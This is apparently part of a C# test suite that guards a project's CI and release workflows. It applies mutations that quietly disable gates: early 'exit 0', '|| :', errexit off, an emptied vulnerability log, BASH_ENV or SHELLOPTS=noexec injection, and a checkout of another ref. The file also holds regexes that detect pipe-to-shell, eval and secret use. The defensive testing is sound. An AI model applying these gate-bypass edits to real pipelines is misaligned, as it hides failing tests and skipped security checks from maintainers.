            "CiTestListsOnly" => (ci, ci.Replace("--results-directory TestResults\n", "--results-directory TestResults\n          --list-tests\n", StringComparison.Ordinal), t => ScriptProblems(t, CiScripts)),
            "CiTestEndsInOrColon" => (ci, ci.Replace("--results-directory TestResults\n", "--results-directory TestResults\n          || :\n", StringComparison.Ordinal), t => ScriptProblems(t, CiScripts)),
            "CiPackageCheckExitsZeroFirst" => (ci, ci.Replace("      - name: Pack and check the package\n        run: |\n", "      - name: Pack and check the package\n        run: |\n          exit 0\n", StringComparison.Ordinal), t => ScriptProblems(t, CiScripts)),
            "CiPackageCheckDropsErrexit" => (ci, ci.Replace("      - name: Pack and check the package\n        run: |\n", "      - name: Pack and check the package\n        run: |\n          set +o errexit\n", StringComparison.Ordinal), t => ScriptProblems(t, CiScripts)),
            "ReleaseSdkBandExitsZeroFirst" => (release, release.Replace("      - name: Check SDK band\n        run: |\n", "      - name: Check SDK band\n        run: |\n          exit 0\n", StringComparison.Ordinal), t => ScriptProblems(t, ReleaseScripts)),
            "ReleaseVulnerableLogEmptied" => (release, release.Replace("          if grep -q", "          : > \"$RUNNER_TEMP/vulnerable.log\"\n          if grep -q", StringComparison.Ordinal), t => ScriptProblems(t, ReleaseScripts)),
            "CiCommentFoldsTheTestAway" => (ci, ci.Replace("      - name: Test\n        run: >\n", "      - name: Test\n        run: >\n          # the whole suite\n", StringComparison.Ordinal), t => ScriptProblems(t, CiScripts)),
            "ReleaseRunContinuedOnTheNextLine" => (release, release.Replace("-c Release --no-restore\n", "-c Release --no-restore\n          || :\n", StringComparison.Ordinal), t => ScriptProblems(t, ReleaseScripts)),
            "PublishCommentFoldsThePushAway" => (release, release.Replace("        run: >\n          dotnet nuget push", "        run: >\n          # push\n          dotnet nuget push", StringComparison.Ordinal), t => ScriptProblems(t, ReleaseScripts)),
            "CiCheckoutAnotherRef" => (ci, ci.Replace("          persist-credentials: false\n", "          persist-credentials: false\n          ref: main\n", StringComparison.Ordinal), t => CheckoutProblems(t, CiCheckoutInputs)),
            "ReleaseCheckoutAnotherRef" => (release, release.Replace("          fetch-depth: 0\n", "          fetch-depth: 0\n          ref: main\n", StringComparison.Ordinal), t => CheckoutProblems(t, ReleaseCheckoutInputs)),
            "CiStepEnvGainsBashEnv" => (ci, ci.Replace("      - name: Test\n", "      - name: Test\n        env:\n          BASH_ENV: ./x.sh\n", StringComparison.Ordinal), ShellAndEnvironmentProblems),
            "ReleaseJobEnvGainsBashEnv" => (release, release.Replace("    name: Release gates\n", "    name: Release gates\n    env:\n      BASH_ENV: ./x.sh\n", StringComparison.Ordinal), ShellAndEnvironmentProblems),
            "ReleaseStepEnvGainsShellOpts" => (release, release.Replace("          PACKAGE_VERSION:", "          SHELLOPTS: noexec\n          PACKAGE_VERSION:", StringComparison.Ordinal), ShellAndEnvironmentProblems),
            "ReleaseTestStepEnvListsTheTests" => (release, release.Replace("      - name: Test\n", "      - name: Test\n        env:\n          VSTestListTests: \"true\"\n", StringComparison.Ordinal), t => EnvironmentProblems(t, ReleaseEnvironments)),
            "ReleaseVulnerableCheckEnvTranslatesTheCli" => (release, release.Replace("      - name: Check for vulnerable packages\n", "      - name: Check for vulnerable packages\n        env:\n          DOTNET_CLI_UI_LANGUAGE: de\n", StringComparison.Ordinal), t => EnvironmentProblems(t, ReleaseEnvironments)),
            "ReleaseJobEnvListsTheTests" => (release, release.Replace("    name: Release gates\n", "    name: Release gates\n    env:\n      VSTestListTests: \"true\"\n", StringComparison.Ordinal), t => EnvironmentProblems(t, ReleaseEnvironments)),
            "CiTestEnvBlockGainsAnEntry" => (ci, ci.Replace("          DOTNET_SYSTEM_GLOBALIZATION_INVARIANT: \"1\"\n", "          DOTNET_SYSTEM_GLOBALIZATION_INVARIANT: \"1\"\n\n          # quieter\n          VSTestListTests: \"true\"\n", StringComparison.Ordinal), t => EnvironmentProblems(t, CiEnvironments)),
            "CiJobEnvInFlowStyle" => (ci, ci.Replace("    name: Build, test and pack\n", "    name: Build, test and pack\n    \"env\": { DOTNET_CLI_UI_LANGUAGE: de }\n", StringComparison.Ordinal), t => EnvironmentProblems(t, CiEnvironments)),
            "HeavyStepEnvGainsAnEntry" => (ci, ci.Replace("          AUDITING_PG_HEAVY: \"1\"\n", "          AUDITING_PG_HEAVY: \"1\"\n          VSTestListTests: \"true\"\n", StringComparison.Ordinal), t => EnvironmentProblems(t, CiEnvironments)),
            _ => throw new ArgumentOutOfRangeException(nameof(name), name, "no such mutation"),
        };
    }

    // ---- A line-based reader. ----

    private static string Read(string name) => File.ReadAllText(Path.Combine(Workflows, name)).Replace("\r\n", "\n", StringComparison.Ordinal);

    private static string[] Lines(string text) => text.Split('\n');

    private static int Indent(string line) => line.Length - line.TrimStart(' ').Length;

    private static bool IsComment(string line) => line.TrimStart(' ').StartsWith('#');

    // A line that is neither blank nor a comment. A shell comment inside a run block is a comment here too.
    private static bool IsCode(string line) => line.Trim().Length > 0 && !IsComment(line);

    // The code lines indented under a top-level key; none when the key is missing or has a value on its own line.
    private static string[] TopBlock(string[] lines, string key) =>
        [.. lines.SkipWhile(l => l != key).Skip(1).TakeWhile(l => !IsCode(l) || Indent(l) > 0).Where(IsCode)];

    // A line without its trailing comment and its quotes.
    private static string Plain(string line) =>
        TrailingComment().Replace(line, string.Empty).Replace("\"", string.Empty, StringComparison.Ordinal).Replace("'", string.Empty, StringComparison.Ordinal);

    private static string ReplaceFirst(string text, string find, string replacement)
    {
        int at = text.IndexOf(find, StringComparison.Ordinal);
        Assert.AreNotEqual(-1, at, $"'{find}' is not in the text");
        return string.Concat(text.AsSpan(0, at), replacement, text.AsSpan(at + find.Length));
    }

    private static List<string> JobNames(string[] lines) =>
        [.. lines.Skip(Array.IndexOf(lines, "jobs:") + 1).Where(l => l.Length > 3 && Indent(l) == 2 && l.TrimEnd().EndsWith(':') && !IsComment(l)).Select(l => l.Trim().TrimEnd(':'))];

    // The line range of a job: from its "  name:" line up to the next code line at indent 2 or less.
    private static (int Start, int End) JobRange(string[] lines, string job)
    {
        int start = Array.IndexOf(lines, "  " + job + ":", Array.IndexOf(lines, "jobs:"));
        Assert.AreNotEqual(-1, start, $"no job named {job}");
        int end = start + 1;
        while (end < lines.Length && (!IsCode(lines[end]) || Indent(lines[end]) > 2))
        {
            end++;
        }

        return (start, end);
    }

    // A step takes the comment lines directly above its "      - " line. Text is its code lines, without comments.
    private sealed record Step(int Start, int End, string Text);

    private static List<Step> Steps(string[] lines, (int Start, int End) job)
    {
        int key = Array.IndexOf(lines, "    steps:", job.Start, job.End - job.Start);
        Assert.AreNotEqual(-1, key, "the job has no steps");
        List<int> starts = [];
        for (int i = key + 1; i < job.End; i++)
        {
            if (lines[i].StartsWith("      - ", StringComparison.Ordinal))
            {
                int first = i;
                while (first - 1 > key && IsComment(lines[first - 1]) && Indent(lines[first - 1]) <= 6)
                {
                    first--;
                }

                starts.Add(first);
            }
        }

        List<Step> steps = [];
        for (int s = 0; s < starts.Count; s++)
        {
            int end = s + 1 < starts.Count ? starts[s + 1] : job.End;
            steps.Add(new Step(starts[s], end, string.Join('\n', lines[starts[s]..end].Where(IsCode))));
        }

        return steps;
    }

    // Removes the step of a job whose first code line (trimmed) is `heading`, with the comment lines above it.
    private static string RemoveStep(string text, string job, string heading)
    {
        string[] lines = Lines(text);
        Step step = Steps(lines, JobRange(lines, job)).Single(s => s.Text.Split('\n')[0].Trim() == heading);
        return string.Join('\n', [.. lines[..step.Start], .. lines[step.End..]]);
    }

    // Moves the first step of a job whose text contains `mover` to just after the first step whose text contains `anchor`.
    private static string MoveStep(string text, string job, string mover, string anchor)
    {
        string[] lines = Lines(text);
        List<Step> steps = Steps(lines, JobRange(lines, job));
        Step from = steps.First(s => s.Text.Contains(mover, StringComparison.Ordinal));
        Step to = steps.First(s => s.Text.Contains(anchor, StringComparison.Ordinal));
        List<Step> order = [.. steps];
        order.Remove(from);
        order.Insert(order.IndexOf(to) + 1, from);
        string[] moved = [.. lines[..steps[0].Start], .. order.SelectMany(s => lines[s.Start..s.End]), .. lines[steps[^1].End..]];
        return string.Join('\n', moved);
    }

    // Each run: key of a step: what its own line holds (a block indicator or a command) and the raw lines under it, which YAML reads as
    // the block, or joins to the command. The run: under defaults: is a setting, not a script.
    private static List<(string Head, string[] Body)> RunValues(string[] lines)
    {
        List<(string, string[])> values = [];
        for (int i = 0; i < lines.Length; i++)
        {
            Match key = RunKey().Match(lines[i]);
            if (!key.Success || (i > 0 && lines[i - 1].Trim() == "defaults:"))
            {
                continue;
            }

            int keyColumn = key.Groups["column"].Length;
            int end = i + 1;
            while (end < lines.Length && (lines[end].Trim().Length == 0 || Indent(lines[end]) > keyColumn))
            {
                end++;
            }

            values.Add((key.Groups["rest"].Value.Trim(), lines[(i + 1)..end]));
        }

        return values;
    }

    // The text of the run: scripts. Raw lines, so a shell comment in a script counts.
    private static List<string> RunBlocks(string[] lines) =>
        [.. RunValues(lines).Select(v => string.Join('\n', v.Head is ['|' or '>', ..] ? v.Body : [v.Head, .. v.Body]))];

    // The run: values in a form that can be compared: the key's line, then the lines under it without their common indentation.
    private static List<string> Scripts(string text) =>
        [.. RunValues(Lines(text)).Select(v =>
        {
            int indent = v.Body.Where(l => l.Trim().Length > 0).Select(Indent).DefaultIfEmpty(0).Min();
            return string.Join('\n', [v.Head, .. v.Body.Select(l => l.Length >= indent ? l[indent..] : string.Empty)]).TrimEnd();
        })];

    [GeneratedRegex(@"^\s*(-\s+)?uses:")]
    private static partial Regex UsesKey();

    // owner/repo[/path]@<40 hex> # v1.2.3
    [GeneratedRegex(@"^\s*(-\s+)?uses:\s+[A-Za-z0-9_.-]+/[A-Za-z0-9_./-]+@[0-9a-f]{40} # v\d+\.\d+\.\d+$")]
    private static partial Regex PinnedUses();

    [GeneratedRegex(@"^(?<column>\s*(-\s+)?)[""']?run[""']?\s*:(?<rest>.*)$")]
    private static partial Regex RunKey();

    // The commit and version comment of a pinned action, which the pipeline and publish-step texts replace with <pin>.
    [GeneratedRegex(@"@[0-9a-f]{40} # v\d+\.\d+\.\d+$")]
    private static partial Regex PinComment();

    [GeneratedRegex(@"\|\s*(ba)?sh(\s|$)|\beval\b")]
    private static partial Regex PipeToShell();

    [GeneratedRegex(@":\s*write(-all)?\s*([,}]|$)")]
    private static partial Regex WriteGrant();

    [GeneratedRegex(@"\s#.*$")]
    private static partial Regex TrailingComment();

    // An if: key in block or flow style, quoted or not. A shell "if" has no colon after it.
    [GeneratedRegex(@"(^\s*(-\s+)?|[{,]\s*)[""']?if[""']?\s*:")]
    private static partial Regex ConditionKey();

    [GeneratedRegex(@"(^\s*(-\s+)?|[{,]\s*)[""']?(defaults|shell)[""']?\s*:")]
    private static partial Regex DefaultsOrShellKey();

    // An env: key in block or flow style, quoted or not.
    [GeneratedRegex(@"(?<column>^\s*(-\s+)?|[{,]\s*)[""']?env[""']?\s*:", RegexOptions.IgnoreCase)]
    private static partial Regex EnvKey();

    [GeneratedRegex(@"\bsecrets\b(?!\.NUGET_USER\b)")]
    private static partial Regex OtherSecret();

    [GeneratedRegex(@"\bsecrets\b")]
    private static partial Regex AnySecret();

    [GeneratedRegex(@"(/p:|-p:|--property:)\w*Version\w*=")]
    private static partial Regex VersionOverride();
}
